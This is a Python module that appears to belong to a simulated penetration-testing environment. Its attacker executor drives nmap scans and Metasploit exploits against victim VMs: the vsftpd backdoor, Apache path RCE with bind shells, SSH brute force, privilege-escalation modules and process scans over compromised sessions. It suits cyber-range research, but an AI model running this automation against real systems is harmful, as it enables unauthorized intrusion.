# tool_executors/attacker_tool_executor.py
import shlex
import os
import random
from typing import Optional, Tuple, Dict, Any, List, Set
from config.simulation_config import (
    NASIM_SUBNET_RANGES_MAPPING,
    ATTACKER_IPS,
    NASIM_SCENARIO_NAME,
    USERS_FILE_PATH,
    PASSWORDS_FILE_PATH,
)
from nasim.scenarios.benchmark import AVAIL_STATIC_BENCHMARKS
import yaml
from typing import TYPE_CHECKING
from utils.component_logger import ComponentLogger

if TYPE_CHECKING:
    from nasim.envs.action import Action, PrivilegeEscalation, ServiceScan, Exploit, OSScan, SubnetScan

# from nasim_source.action import SubnetScan, ProcessScan, PrivilegeEscalation

# Assume command_executor is located in the sibling utils package
from utils.command_executor import execute_local_command_in_ns, CommandResult
from utils.result_parser import parse_nmap_service_scan_xml, parse_nmap_os_scan_xml, parse_nmap_subnet_scan_xml, parse_exploit_output
from utils.msf_rpc_manager import MsfRpcManager

# ATTACKER_NAMESPACE should be taken from the shared simulation config file
# Example: from config.simulation_config import ATTACKER_NAMESPACE
ATTACKER_NAMESPACE = "attacker_ns"

class AttackerToolExecutor:
    def __init__(
        self,
        victim_vms_mapping: Dict[Tuple[int, int], str],
        subnet_ranges_map: Optional[Dict[int, str]] = None,
        attacker_config: Optional[Dict[str, Any]] = None,
        use_msf_console: bool = False,
    ):
        self.victim_vms_mapping = victim_vms_mapping
        self.subnet_ranges_map = subnet_ranges_map if subnet_ranges_map is not None else {}
        self.config = attacker_config if attacker_config is not None else {}
        self.logger = ComponentLogger.get_attacker_logger()
        
        # Initialize MsfRpcManager to interact via msfrpcd
        attacker_ip = ATTACKER_IPS[0] if ATTACKER_IPS else "127.0.0.1"
        self.attacker_ip = attacker_ip
        # By default LHOST is the gateway (.1) in the same subnet as attacker_ip.
        # Allow overriding via ``lhost_ip`` in the config.
        octets = attacker_ip.split(".")
        default_lhost = ".".join(octets[:-1] + ["1"])
        self.lhost_ip = self.config.get("lhost_ip", default_lhost)
        env_flag = os.environ.get("MSF_CONSOLE", "0") == "1"
        self.use_msf_console = use_msf_console or env_flag
        self.msf_manager = MsfRpcManager(
            ATTACKER_NAMESPACE, host=attacker_ip, use_console=self.use_msf_console
        )
        
        # Enhanced logging and tracking
        import uuid
        self.executor_session_id = str(uuid.uuid4())[:8]
        self.total_operations = 0
        self.successful_operations = 0
        self.failed_operations = 0
        
        self.logger.info(f"🆔 AttackerToolExecutor Session ID: {self.executor_session_id}")
        self.logger.info(f"🎯 Initialized with {len(self.victim_vms_mapping)} victim VMs mapping")
        self.logger.info(f"🌐 Subnet ranges for scan: {self.subnet_ranges_map}")
        self.logger.info("🚀 AttackerToolExecutor initialized with msfrpcd persistent session")
        self.logger.info(f"⚙️  Metasploit console mode: {self.use_msf_console}")

        # Log security event: Attacker tool initialized
        self.logger.info(f"🔒 SECURITY EVENT: AttackerToolExecutor initialized (Session: {self.executor_session_id})")

        # Cache topology loaded from NASim scenario for subnet connectivity check
        self._scenario_topology: Optional[List[List[int]]] = None

        # Cache to store completed OSScan results, avoiding repeated scans
        # Key is the target IP, value is a result dict {"stdout", "stderr", "return_code", "parsed_data"}
        self._os_scan_cache: Dict[str, Dict[str, Any]] = {}
        # Cache ServiceScan results along with the service decoy version to skip scans when unchanged
        self._service_scan_cache: Dict[str, Dict[str, Any]] = {}
        self._service_scan_cache_version: Dict[str, int] = {}
    
    def _log_operation_start(self, operation_name: str, target: str = "", additional_info: str = ""):
        """Log the start of an operation with correlation tracking"""
        import uuid
        operation_id = str(uuid.uuid4())[:8]
        self.total_operations += 1
        
        self.logger.info(f"🎬 OPERATION START [ID: {operation_id}] - {operation_name}")
        self.logger.info(f"🎯 Target: {target}")
        if additional_info:
            self.logger.info(f"ℹ️  Info: {additional_info}")
        self.logger.info(f"📊 Session Stats - Total: {self.total_operations}, Success: {self.successful_operations}, Failed: {self.failed_operations}")
        
        return operation_id
    
    def _log_operation_end(self, operation_id: str, operation_name: str, success: bool, result_summary: str = ""):
        """Log the end of an operation"""
        if success:
            self.successful_operations += 1
            self.logger.info(f"✅ OPERATION SUCCESS [ID: {operation_id}] - {operation_name}")
        else:
            self.failed_operations += 1
            self.logger.error(f"❌ OPERATION FAILED [ID: {operation_id}] - {operation_name}")
            
        if result_summary:
            self.logger.info(f"📋 Result Summary [ID: {operation_id}]: {result_summary}")
            
        success_rate = (self.successful_operations / self.total_operations * 100) if self.total_operations > 0 else 0
        self.logger.info(f"📊 Updated Success Rate: {success_rate:.1f}% ({self.successful_operations}/{self.total_operations})")
    
    def cleanup(self):
        """Cleanup resources with enhanced logging"""
        try:
            self.logger.info(f"🧹 Cleanup AttackerToolExecutor (Session: {self.executor_session_id})")
            
            # Log final statistics
            success_rate = (self.successful_operations / self.total_operations * 100) if self.total_operations > 0 else 0
            self.logger.info(f"📊 FINAL ATTACKER STATISTICS (Session: {self.executor_session_id}):")
            self.logger.info(f"  📈 Total operations: {self.total_operations}")
            self.logger.info(f"  ✅ Successful operations: {self.successful_operations}")
            self.logger.info(f"  ❌ Failed operations: {self.failed_operations}")
            self.logger.info(f"  📊 Success rate: {success_rate:.1f}%")
            
            # Shutdown MsfRpcManager
            if hasattr(self, 'msf_manager'):
                self.msf_manager.shutdown()
                
            # Log security event: Attacker tool cleanup
            self.logger.info(f"🔒 SECURITY EVENT: AttackerToolExecutor cleanup completed (Session: {self.executor_session_id})")
            
        except Exception as e:
            self.logger.error(f"💥 Error during AttackerToolExecutor cleanup: {str(e)}")
    
    def __enter__(self):
        """Context manager enter"""
        return self
    
    def __exit__(self, exc_type, exc_val, exc_tb):
        """Context manager exit"""
        self.cleanup()


    def _get_target_ip(self, nasim_target: Any) -> Optional[str]:
        """Get the real IP from a NASim action target."""
        if not isinstance(nasim_target, tuple) or len(nasim_target) != 2:
            self.logger.warning(f"Invalid target: {nasim_target}. Must be a tuple (subnet, host).")
            return None

        target_vm_ip = self.victim_vms_mapping.get(nasim_target)
        if not target_vm_ip:
            self.logger.warning(f"Could not find a real IP for NASim target {nasim_target} in the mapping.")
        return target_vm_ip

    def _get_used_lports(self, target_ip: Optional[str] = None) -> set:
        """Return bind shell ports already used by existing sessions.

        If ``target_ip`` is provided, only ports bound on that IP are returned.
        """
        used_ports = set()
        sessions = self.msf_manager.get_sessions()
        for details in sessions.values():
            peer = details.get("tunnel_peer")
            if peer and ":" in peer:
                ip, port_str = peer.rsplit(":", 1)
                if target_ip is None or ip == target_ip:
                    try:
                        used_ports.add(int(port_str))
                    except ValueError:
                        continue
        return used_ports

    def _choose_free_lport(self, start: int = 1024, end: int = 65535) -> int:
        """Select an unused local port for bind shells across all targets."""
        used = self._get_used_lports()
        for _ in range(100):
            port = random.randint(start, end)
            if port not in used:
                return port
        for port in range(start, end + 1):
            if port not in used:
                return port
        return start

    def get_session_target_ips(self) -> Set[str]:
        """Return unique IPs of targets that have an active Metasploit session."""
        sessions = self.msf_manager.get_sessions()
        target_ips: Set[str] = set()
        for details in sessions.values():
            ip = details.get("target_host") or details.get("session_host")
            if not ip:
                peer = details.get("tunnel_peer")
                if peer and ":" in peer:
                    ip, _ = peer.rsplit(":", 1)
            if ip:
                target_ips.add(str(ip))
        return target_ips

    def get_session_host_count(self) -> int:
        """Return number of unique target hosts with active sessions."""
        return len(self.get_session_target_ips())

    def _load_scenario_topology(self) -> List[List[int]]:
        """Load scenario topology from YAML once and cache it."""
        if self._scenario_topology is not None:
            return self._scenario_topology

        scenario_def = AVAIL_STATIC_BENCHMARKS.get(NASIM_SCENARIO_NAME)
        if not scenario_def:
            self.logger.error(
                f"Could not find scenario definition '{NASIM_SCENARIO_NAME}' in AVAIL_STATIC_BENCHMARKS"
            )
            self._scenario_topology = []
            return self._scenario_topology

        scenario_file = scenario_def.get("file")
        try:
            with open(scenario_file, "r", encoding="utf-8") as f:
                scenario_data = yaml.safe_load(f)
            topology = scenario_data.get("topology", [])
            if not isinstance(topology, list):
                raise ValueError("Invalid topology in the scenario file")
            self._scenario_topology = topology
        except Exception as e:  # pragma: no cover - file handling robustness
            self.logger.error(f"Error loading topology from {scenario_file}: {e}")
            self._scenario_topology = []

        return self._scenario_topology

    def execute_subnet_scan(self, source_host_nasim_addr: Tuple[int, int]) -> Tuple[bool, str, Dict[str, Any]]:
        """Execute SubnetScan (similar to ``_perform_subnet_scan`` in
        ``network_sample.PenGymNetwork``).

        This action scans the entire IP range of the source host's subnet
        using Nmap and returns the discovered IP addresses.

        Parameters
        ----------
        source_host_nasim_addr : Tuple[int, int]
            The NASim address of the source host. Only ``subnet_id`` is used to
            determine the IP range to scan.
        """

        self.logger.info(
            f"Executing SubnetScan from NASim source host: {source_host_nasim_addr}"
        )

        # Determine the IP ranges to scan. In addition to the source host's own
        # subnet, also scan the other subnets declared in the configuration so
        # that new hosts in other subnets can be discovered, similar to
        # PenGymNetwork.do_subnet_scan.

        subnet_id_to_scan = source_host_nasim_addr[0]

        ranges_to_scan: List[str] = []

        primary_range = (
            self.subnet_ranges_map.get(subnet_id_to_scan)
            or NASIM_SUBNET_RANGES_MAPPING.get(subnet_id_to_scan)
        )
        if primary_range:
            ranges_to_scan.append(primary_range)
        else:
            msg = (
                f"Could not find an IP range for subnet ID {subnet_id_to_scan} in"
                " subnet_ranges_map or NASIM_SUBNET_RANGES_MAPPING."
            )
            self.logger.error(msg)
            return False, msg, {"parsed_data": {"error": msg}}

        mapping = {**NASIM_SUBNET_RANGES_MAPPING, **self.subnet_ranges_map}

        connected_subnets: List[int] = []
        topology = self._load_scenario_topology()
        if topology and subnet_id_to_scan < len(topology):
            for dest_id, connected in enumerate(topology[subnet_id_to_scan]):
                if dest_id == 0 or dest_id == subnet_id_to_scan:
                    continue
                if connected == 1:
                    connected_subnets.append(dest_id)
        else:
            self.logger.warning(
                "Could not determine the topology or subnet_id exceeds the topology size. "
                "Will scan all subnets in the mapping."
            )
            connected_subnets = [sid for sid in mapping.keys() if sid != subnet_id_to_scan]

        for sid in connected_subnets:
            rng = mapping.get(sid)
            if rng and rng not in ranges_to_scan:
                ranges_to_scan.append(rng)

        subnet_ip_range = " ".join(ranges_to_scan)

        self.logger.info(f"SubnetScan will scan the ranges: {subnet_ip_range}")

        # Use Nmap similar to PenGymNetwork.do_subnet_scan
        command_parts = ["nmap", "-sn", "-oX", "-"] + ranges_to_scan

        stdout, stderr, rc = execute_local_command_in_ns(
            ATTACKER_NAMESPACE, command_parts
        )

        parsed_data: Dict[str, Any] = {}
        tool_os_success = rc == 0

        if tool_os_success:
            try:
                parsed_data = parse_nmap_subnet_scan_xml(stdout, subnet_ip_range)
            except Exception as e:  # pragma: no cover - parser robustness
                parsed_data["error"] = f"SubnetScan parser error: {str(e)}"
                tool_os_success = False

        success = tool_os_success and "error" not in parsed_data
        status_msg = "completed" if success else "failed or parse error"
        message = f"SubnetScan on range {subnet_ip_range} {status_msg}."

        return success, message, {
            "stdout": stdout,
            "stderr": stderr,
            "return_code": rc,
            "parsed_data": parsed_data,
        }
    
    def execute_process_scan_via_shell(self,
                                       target_ip: str,
                                       session_id: Optional[str] = None
                                       ) -> Tuple[bool, str, Dict[str, Any]]:
        """
        Execute ProcessScan via the Metasploit shell on a compromised target.
        Uses MsfRpcManager to communicate with msfrpcd.

        Args:
            target_ip: IP of the target to scan processes
            session_id: ID of the Metasploit session (optional)

        Returns:
            Tuple[bool, str, Dict]: (success, message, result_dict)
        """
        operation_id = self._log_operation_start("ProcessScan via Shell", target_ip, f"Session: {session_id or 'auto-detect'}")
        
        try:
            # Ensure msfrpcd has been initialized
            if not self.msf_manager.is_ready:
                self.logger.warning(f"⚠️  [ID: {operation_id}] msfrpcd not ready, initializing...")
                if not self.msf_manager.start_console():
                    self._log_operation_end(operation_id, "ProcessScan via Shell", False, "msfrpcd initialization failed")
                    return False, "Could not initialize msfrpcd persistent session", {}

            # Command to perform a process scan via the session. Append a unique
            # marker so we know when the command output has finished.
            end_marker = "NASIM_PS_DONE"
            process_scan_cmd = f"ps -ef; echo {end_marker}"
            self.logger.info(f"🔍 [ID: {operation_id}] Process scan command: {process_scan_cmd}")
            
            # Interact with the session to run the process scan
            if session_id:
                self.logger.info(f"🔗 [ID: {operation_id}] Using the specified session: {session_id}")
                success, response = self.msf_manager.interact_with_session(session_id, process_scan_cmd, [end_marker])
            else:
                # Get an available session if session_id is not specified
                self.logger.info(f"🔍 [ID: {operation_id}] Auto-detecting available sessions...")
                sessions = self.msf_manager.get_sessions()
                if sessions:
                    # Use the first available session
                    available_session_id = list(sessions.keys())[0]
                    self.logger.info(f"🔗 [ID: {operation_id}] Using auto-detected session: {available_session_id}")
                    success, response = self.msf_manager.interact_with_session(available_session_id, process_scan_cmd, [end_marker])
                else:
                    self.logger.warning(f"❌ [ID: {operation_id}] No session available to perform the process scan")
                    self._log_operation_end(operation_id, "ProcessScan via Shell", False, "No sessions available")
                    return False, "No session available", {}
            
            parsed_data = {}
            
            if success:
                self.logger.info(f"✅ [ID: {operation_id}] ProcessScan response received from {target_ip}")
                try:
                    # Parse output to get the list of processes
                    if response:
                        # Search for processes in the output
                        process_lines = []
                        lines = response.split('\n')
                        # Remove the end marker from output if present
                        lines = [ln for ln in lines if end_marker not in ln]

                        # Important process patterns for security assessment
                        important_processes = ['tomcat', 'apache', 'mysql', 'ssh', 'ftp', 'smtp', 'daclsvc', 'schtask', 'nginx', 'httpd', 'postgres', 'redis', 'mongodb']

                        # Find the lines containing process information
                        for line in lines:
                            line = line.strip()
                            if line and any(proc in line.lower() for proc in important_processes):
                                process_lines.append(line)
                                # Log each important process found
                                self.logger.info(f"🎯 [ID: {operation_id}] Important process found: {line}")

                        self.logger.info(f"📊 [ID: {operation_id}] ProcessScan detected {len(process_lines)} important processes on {target_ip}")
                        
                        # Log security events for specific processes
                        for proc_line in process_lines:
                            if any(db in proc_line.lower() for db in ['mysql', 'postgres', 'mongodb', 'redis']):
                                self.logger.info(f"🔒 SECURITY EVENT [ID: {operation_id}]: DATABASE process detected - {proc_line}")
                            elif any(web in proc_line.lower() for web in ['apache', 'nginx', 'httpd', 'tomcat']):
                                self.logger.info(f"🔒 SECURITY EVENT [ID: {operation_id}]: WEB SERVER process detected - {proc_line}")
                            elif 'ssh' in proc_line.lower():
                                self.logger.info(f"🔒 SECURITY EVENT [ID: {operation_id}]: SSH service detected - {proc_line}")
                        
                        parsed_data = {
                            "processes_found_by_shell": process_lines,
                            "total_processes": len(process_lines),
                            "scan_command": process_scan_cmd,
                            "target_ip": target_ip,
                            "session_used": session_id or available_session_id,
                            "message": f"Process scan completed via MsfRpcManager on {target_ip}"
                        }
                        
                        result_summary = f"Found {len(process_lines)} important processes on {target_ip}"
                        self._log_operation_end(operation_id, "ProcessScan via Shell", True, result_summary)
                        
                    else:
                        self.logger.warning(f"⚠️  [ID: {operation_id}] ProcessScan returned no output from {target_ip}")
                        parsed_data = {
                            "processes_found_by_shell": [],
                            "message": "No output from process scan via MsfRpcManager",
                            "target_ip": target_ip
                        }
                        self._log_operation_end(operation_id, "ProcessScan via Shell", False, "No output received")
                        
                except Exception as e:
                    parsed_data["error"] = f"ProcessScan parser error: {str(e)}"
                    self.logger.error(f"💥 [ID: {operation_id}] ProcessScan parser error for {target_ip}: {str(e)}")
                    self._log_operation_end(operation_id, "ProcessScan via Shell", False, f"Parser error: {str(e)}")
            else:
                self.logger.error(f"❌ [ID: {operation_id}] ProcessScan failed via MsfRpcManager on {target_ip}")
                self._log_operation_end(operation_id, "ProcessScan via Shell", False, "MSF command execution failed")
            
            return success, "Process scan via MsfRpcManager executed", {
                "stdout": response, "stderr": "", "return_code": 0 if success else 1, "parsed_data": parsed_data
            }
            
        except Exception as e:
            error_msg = f"ProcessScan error with MsfRpcManager for {target_ip}: {str(e)}"
            self.logger.error(f"💥 [ID: {operation_id}] {error_msg}")
            self._log_operation_end(operation_id, "ProcessScan via Shell", False, f"Exception: {str(e)}")
            return False, error_msg, {"parsed_data": {"error": error_msg}}

    def execute_privilege_escalation_exploit(self,
                                             target_ip: str,
                                             privesc_action: "PrivilegeEscalation",
                                             session_id: Optional[str] = None
                                             ) -> Tuple[bool, str, Dict[str, Any]]:
        """
        Execute a privilege escalation exploit via MsfRpcManager.

        Args:
            target_ip: IP of the target
            privesc_action: Privilege escalation action from NASim
            session_id: ID of the current Metasploit session (optional)

        Returns:
            Tuple[bool, str, Dict]: (success, message, result_dict)
        """
        operation_id = self._log_operation_start("Privilege Escalation Exploit", target_ip, 
                                                f"Action: {privesc_action.name}, Process: {privesc_action.process}, Session: {session_id or 'auto-detect'}")
        
        try:
            # Ensure msfrpcd has been initialized
            if not self.msf_manager.is_ready:
                self.logger.warning(f"⚠️  [ID: {operation_id}] msfrpcd not ready, initializing...")
                if not self.msf_manager.start_console():
                    self._log_operation_end(operation_id, "Privilege Escalation Exploit", False, "msfrpcd initialization failed")
                    return False, "Could not initialize msfrpcd persistent session", {}

            # Determine the module and options based on the process
            module_path = ""
            options = {"RHOSTS": target_ip}
            payload_path: Optional[str] = None
            payload_opts: Optional[Dict[str, str]] = None
            
            # Log security event: Privilege escalation attempt
            self.logger.info(f"🔒 SECURITY EVENT [ID: {operation_id}]: PRIVILEGE ESCALATION ATTEMPT on {target_ip} targeting process {privesc_action.process}")
            
            # Map process names to privilege escalation modules
            privesc_modules = {
                "daclsvc": "exploit/windows/local/service_permissions",
                "schtask": "exploit/windows/local/ms10_092_schelevator", 
                "tomcat": "exploit/multi/http/tomcat_mgr_upload",
                "mysql": "exploit/linux/mysql/mysql_udf_payload",
                "apache": "exploit/unix/webapp/php_include"
            }
            
            module_path = privesc_modules.get(privesc_action.process.lower())
            
            if not module_path:
                # Default privilege escalation module for unknown processes
                module_path = "exploit/windows/local/bypassuac_injection"
                self.logger.warning(f"⚠️  [ID: {operation_id}] Unknown process '{privesc_action.process}', using default privesc module: {module_path}")
            else:
                self.logger.info(f"🎯 [ID: {operation_id}] Selected privesc module: {module_path} for process: {privesc_action.process}")
            
            # Add the session to options if available
            if session_id:
                options["SESSION"] = session_id
                self.logger.info(f"🔗 [ID: {operation_id}] Using specified session: {session_id}")
            else:
                # Auto-detect session
                sessions = self.msf_manager.get_sessions()
                if sessions:
                    available_session_id = list(sessions.keys())[0]
                    options["SESSION"] = available_session_id
                    self.logger.info(f"🔗 [ID: {operation_id}] Auto-detected session: {available_session_id}")
                else:
                    self.logger.warning(f"⚠️  [ID: {operation_id}] No sessions available for privilege escalation")

            # Log the options being used
            self.logger.info(f"⚙️  [ID: {operation_id}] Privesc options: {options}")

            # Execute the privilege escalation exploit
            success, response, parsed_result = self.msf_manager.execute_exploit(module_path, options)
            
            if success:
                self.logger.info(f"✅ [ID: {operation_id}] PrivilegeEscalation command executed successfully")
                
                # Check the privilege escalation result
                if parsed_result.get("exploit_successful"):
                    self.logger.info(f"🎉 [ID: {operation_id}] PRIVILEGE ESCALATION SUCCEEDED on {target_ip}!")
                    
                    # Log security event: Successful privilege escalation
                    self.logger.info(f"🔒 SECURITY EVENT [ID: {operation_id}]: PRIVILEGE ESCALATION SUCCESS on {target_ip}")
                    
                    if parsed_result.get("session_opened"):
                        new_session_id = parsed_result.get("session_id")
                        session_type = parsed_result.get("session_type")
                        self.logger.info(f"👑 [ID: {operation_id}] New ELEVATED session created: {new_session_id} ({session_type})")
                        
                        # Log security event: New elevated session
                        self.logger.info(f"🔒 SECURITY EVENT [ID: {operation_id}]: ELEVATED SESSION created - ID: {new_session_id}, Type: {session_type}")
                    
                    result_summary = f"Privilege escalation successful on {target_ip}, new session: {parsed_result.get('session_id', 'unknown')}"
                    self._log_operation_end(operation_id, "Privilege Escalation Exploit", True, result_summary)
                    
                else:
                    self.logger.warning(f"⚠️  [ID: {operation_id}] PrivilegeEscalation may have failed on {target_ip}")
                    result_summary = f"Privilege escalation may have failed on {target_ip}"
                    self._log_operation_end(operation_id, "Privilege Escalation Exploit", False, result_summary)
                    
            else:
                self.logger.error(f"❌ [ID: {operation_id}] PrivilegeEscalation failed on {target_ip}")
                self._log_operation_end(operation_id, "Privilege Escalation Exploit", False, "MSF command execution failed")
            
            return success, "Privilege escalation exploit executed via MsfRpcManager", {
                "stdout": response, "stderr": "", "return_code": 0 if success else 1, 
                "parsed_data": {
                    **parsed_result,
                    "target_ip": target_ip,
                    "privesc_action": privesc_action.name,
                    "process_targeted": privesc_action.process,
                    "module_used": module_path,
                    "session_used": options.get("SESSION"),
                    "operation_id": operation_id
                }
            }
            
        except Exception as e:
            error_msg = f"PrivilegeEscalation error with MsfRpcManager for {target_ip}: {str(e)}"
            self.logger.error(f"💥 [ID: {operation_id}] {error_msg}")
            self._log_operation_end(operation_id, "Privilege Escalation Exploit", False, f"Exception: {str(e)}")
            return False, error_msg, {"parsed_data": {"error": error_msg, "operation_id": operation_id}}
    
    def execute_service_scan(self, target_ip: str, decoy_version: int = 0) -> Tuple[bool, str, Dict[str, Any]]:
        """Execute ServiceScan, using the cache if decoy_version is unchanged."""
        cached_result = self._service_scan_cache.get(target_ip)
        cached_version = self._service_scan_cache_version.get(target_ip)
        if cached_result is not None and cached_version == decoy_version:
            self.logger.info(
                f"ServiceScan for {target_ip} is already in cache (decoy_version={decoy_version}), skipping the actual scan"
            )
            result_copy = cached_result.copy()
            result_copy["cached"] = True
            success_cached = result_copy.get("return_code", 1) == 0
            return success_cached, "ServiceScan result from cache", result_copy

        # Log the start of the service scan
        self.logger.info(f"Starting ServiceScan on target: {target_ip}")

        # Optimize the command to scan faster:
        # -T5: Use the fastest timing template
        # -sS: Perform a SYN scan instead of a TCP connect scan
        # --min-rate 1000: try to send at least 1000 packets/second
        # -F: Fast scan (only scan the 100 most common ports)
        # --max-retries 1: Reduce the number of retries
        # --host-timeout 300s: Timeout per host
        command_parts = [
            "nmap", "-sS", "-T5", "-F", "--open",
            "--max-retries", "1", "--min-rate", "1000",
            "--host-timeout", "300s", "-Pn", "-oX", "-", target_ip
        ]
        # Log the full command to be executed (including sudo ip netns exec)
        full_command_parts = ["sudo", "ip", "netns", "exec", ATTACKER_NAMESPACE] + command_parts
        full_command_str = " ".join(full_command_parts)
        self.logger.info(f"Executing the full optimized ServiceScan command: {full_command_str}")
        
        stdout, stderr, rc = execute_local_command_in_ns(ATTACKER_NAMESPACE, command_parts) # type: ignore
        parsed_data = {"open_ports": {}, "host_status": "unknown", "target_ip": target_ip}
        
        # Log the result of the nmap command execution
        if rc == 0:
            self.logger.info(f"ServiceScan succeeded on {target_ip} - Return code: {rc}")
            # Log the raw nmap output for debugging
            if stdout:
                self.logger.info(f"ServiceScan raw output for {target_ip}:\n{stdout}")
            else:
                self.logger.warning(f"ServiceScan returned no output for {target_ip}")

            try:
                parsed_data = parse_nmap_service_scan_xml(stdout, target_ip)
                # Log the detailed parsed result from the nmap output
                if "open_ports" in parsed_data:
                    services = parsed_data["open_ports"]
                    if services:
                        self.logger.info(f"ServiceScan detected services on {target_ip}: {services}")
                        # Log each service in detail
                        for port_proto, service_name in services.items():
                            self.logger.info(f"  - Port {port_proto}: {service_name}")
                    else:
                        self.logger.info(f"ServiceScan detected no services on {target_ip}")
                else:
                    self.logger.warning(f"ServiceScan has no open_ports information in parsed_data for {target_ip}")

                # Log host status if available
                if "host_status" in parsed_data:
                    host_status = parsed_data["host_status"]
                    self.logger.info(f"ServiceScan host status for {target_ip}: {host_status}")

                # Log the parsed result summary
                self.logger.info(f"ServiceScan parsed data summary for {target_ip}: {parsed_data}")

            except Exception as e:
                parsed_data["error"] = f"ServiceScan parser error: {str(e)}"
                self.logger.error(f"ServiceScan parser error for {target_ip}: {str(e)}")
                # Log the raw output on parser error for debugging
                self.logger.error(f"Raw stdout on parser error: {stdout}")
        else:
            self.logger.error(f"ServiceScan failed on {target_ip} - Return code: {rc}")
            if stderr:
                self.logger.error(f"ServiceScan stderr for {target_ip}: {stderr}")
            if stdout:
                self.logger.error(f"ServiceScan stdout (despite failure) for {target_ip}: {stdout}")
        
        result_dict = {
            "stdout": stdout,
            "stderr": stderr,
            "return_code": rc,
            "parsed_data": parsed_data,
        }

        # Save to cache together with the current decoy version
        self._service_scan_cache[target_ip] = result_dict.copy()
        self._service_scan_cache_version[target_ip] = decoy_version

        return rc == 0, "ServiceScan command executed", result_dict

    def execute_os_scan(self, target_ip: str) -> Tuple[bool, str, Dict[str, Any]]:
        # If an OS scan was already performed on target_ip, return the cached result to avoid repeated scans
        if target_ip in self._os_scan_cache:
            self.logger.info(
                f"OSScan for {target_ip} is already in cache, skipping the actual scan"
            )
            cached_result = self._os_scan_cache[target_ip].copy()
            cached_result["cached"] = True
            success_cached = cached_result.get("return_code", 1) == 0
            return success_cached, "OSScan result from cache", cached_result

        # Log the start of the OS scan
        self.logger.info(f"Starting OSScan on target: {target_ip}")

        # Optimize the command to scan faster:
        # -T4: Aggressive timing template (faster than default)
        # -F: Fast scan (only scan the 100 most common ports instead of 1000)
        # --max-retries 1: Reduce the number of retries
        # --host-timeout 300s: Timeout per host to avoid waiting indefinitely
        # Remove --osscan-guess to be faster
        command_parts = ["nmap", "-O", "-T5", "-F", "--max-retries", "1", 
                        "--host-timeout", "300s", "-Pn", "-oX", "-", target_ip]
        # Log the full command to be executed (including sudo ip netns exec)
        full_command_parts = ["sudo", "ip", "netns", "exec", ATTACKER_NAMESPACE] + command_parts
        full_command_str = " ".join(full_command_parts)
        self.logger.info(f"Executing the full optimized OSScan command: {full_command_str}")
        
        stdout, stderr, rc = execute_local_command_in_ns(ATTACKER_NAMESPACE, command_parts) # type: ignore
        parsed_data = {}
        
        # Log the result of the nmap OS scan command execution
        if rc == 0:
            self.logger.info(f"OSScan succeeded on {target_ip} - Return code: {rc}")
            # Log the raw nmap output for debugging
            if stdout:
                self.logger.info(f"OSScan raw output for {target_ip}:\n{stdout}")
            else:
                self.logger.warning(f"OSScan returned no output for {target_ip}")

            try:
                parsed_data = parse_nmap_os_scan_xml(stdout, target_ip)
                # Log the detailed OS detection result
                if "os_detected" in parsed_data:
                    os_info = parsed_data["os_detected"]
                    if os_info:
                        self.logger.info(f"OSScan detected OS on {target_ip}: {os_info}")
                    else:
                        self.logger.info(f"OSScan could not determine the OS on {target_ip}")

                # Log host status
                if "host_status" in parsed_data:
                    host_status = parsed_data["host_status"]
                    self.logger.info(f"OSScan host status for {target_ip}: {host_status}")

                # Log additional port scan information if available
                if "ports_scanned" in parsed_data:
                    ports_info = parsed_data["ports_scanned"]
                    self.logger.info(f"OSScan ports scanned for {target_ip}: {ports_info}")

                # Log the parsed result summary
                self.logger.info(f"OSScan parsed data summary for {target_ip}: {parsed_data}")

            except Exception as e:
                parsed_data["error"] = f"OSScan parser error: {str(e)}"
                self.logger.error(f"OSScan parser error for {target_ip}: {str(e)}")
                # Log the raw output on parser error for debugging
                self.logger.error(f"Raw stdout on parser error: {stdout}")
        else:
            self.logger.error(f"OSScan failed on {target_ip} - Return code: {rc}")
            if stderr:
                self.logger.error(f"OSScan stderr for {target_ip}: {stderr}")
            if stdout:
                self.logger.error(f"OSScan stdout (despite failure) for {target_ip}: {stdout}")
        
        result_dict = {
            "stdout": stdout,
            "stderr": stderr,
            "return_code": rc,
            "parsed_data": parsed_data,
        }

        # Save the result to cache so it can be reused next time
        self._os_scan_cache[target_ip] = result_dict.copy()

        return rc == 0, "OSScan command executed", result_dict

    def execute_exploit_module(self, target_ip: str, exploit_action: "Exploit") -> Tuple[bool, str, Dict[str, Any]]:
        """
        Execute an exploit module via MsfRpcManager to attack a service on the target.

        Args:
            target_ip: IP of the target
            exploit_action: Exploit action from NASim

        Returns:
            Tuple[bool, str, Dict]: (success, message, result_dict)
        """
        self.logger.info(f"Starting Exploit '{exploit_action.name}' via MsfRpcManager on {target_ip} (service: {exploit_action.service})")

        try:
            # Ensure msfrpcd has been initialized
            if not self.msf_manager.is_ready:
                if not self.msf_manager.start_console():
                    return False, "Could not initialize msfrpcd persistent session", {}

            # Determine the module and options based on the service
            module_path = ""
            options = {"RHOSTS": target_ip}
            use_auxiliary = False  # Flag to determine whether to use exploit or auxiliary
            payload_opts: Optional[Dict[str, str]] = None

            if exploit_action.service.lower() == "ssh":
                # SSH brute force uses an auxiliary module with username and password files
                module_path = "auxiliary/scanner/ssh/ssh_login"
                options.update({
                    "USER_FILE": USERS_FILE_PATH,
                    "PASS_FILE": PASSWORDS_FILE_PATH,
                })
                use_auxiliary = True
                
            elif exploit_action.service.lower() == "ftp":
                # FTP exploit - vsftpd backdoor only
                module_path = "exploit/unix/ftp/vsftpd_234_backdoor"
                options["WfsDelay"] = 120
                payload_path = "cmd/unix/interact"
                    
            elif exploit_action.service.lower() == "http":
                # HTTP exploit - Apache normalize path RCE
                module_path = "exploit/multi/http/apache_normalize_path_rce"
                options.update({
                    "RPORT": 80,
                    "SSL": False
                })
                payload_path = "linux/x64/shell/bind_tcp"
                chosen_port = self._choose_free_lport()
                payload_opts = {"LPORT": str(chosen_port)}
                self.logger.info(f"Selected LPORT {chosen_port} for payload")

            elif exploit_action.service.lower() == "samba":
                # Samba exploit
                module_path = "exploit/linux/samba/is_known_pipename"
                
            elif exploit_action.service.lower() == "smtp":
                # SMTP exploit
                module_path = "exploit/linux/smtp/haraka"
                options["RPORT"] = "25"
                
            else:
                self.logger.error(f"Service '{exploit_action.service}' for Exploit is not supported")
                return False, f"Exploit service '{exploit_action.service}' is not supported.", {
                    "parsed_data": {"error": f"Unsupported exploit service: {exploit_action.service}"}
                }

            # Execute the exploit or auxiliary module
            if use_auxiliary:
                success, response, parsed_result = self.msf_manager.execute_auxiliary(module_path, options)
            else:
                success, response, parsed_result = self.msf_manager.execute_exploit(
                    module_path, options, payload_path, payload_opts
                )
            
            # Parse the result in detail
            if success:
                self.logger.info(f"Exploit succeeded via MsfRpcManager: {exploit_action.name} on {target_ip}")

